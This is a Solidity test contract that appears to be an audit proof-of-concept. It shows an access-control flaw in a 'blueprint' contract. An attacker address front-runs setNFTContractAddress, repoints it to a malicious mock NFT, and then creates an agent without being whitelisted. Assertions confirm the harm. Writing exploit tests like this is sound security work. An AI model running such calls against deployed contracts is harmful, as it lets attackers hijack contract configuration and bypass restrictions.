// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L02_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        MockERC721 maliciousNFT = new MockERC721();
        maliciousNFT.mint(attacker, 1);

        // Attacker front-runs the owner's setNFTContractAddress tx.
        // The claim requires this to succeed (no access control). Assert the harm.
        vm.prank(attacker);
        blueprint.setNFTContractAddress(address(maliciousNFT));

        assertEq(blueprint.nftContractAddress(), address(maliciousNFT), "NFT contract not repointed");

        // Attacker mints on malicious NFT and creates an agent without whitelist.
        vm.prank(attacker);
        blueprint.createAgentWithNFT(projectId, "prop", dummyAddress, "https://app.crestal.network", 1);

        assertTrue(blueprint.isWhitelistUser(attacker) == false, "attacker should not be whitelisted");
    }
}

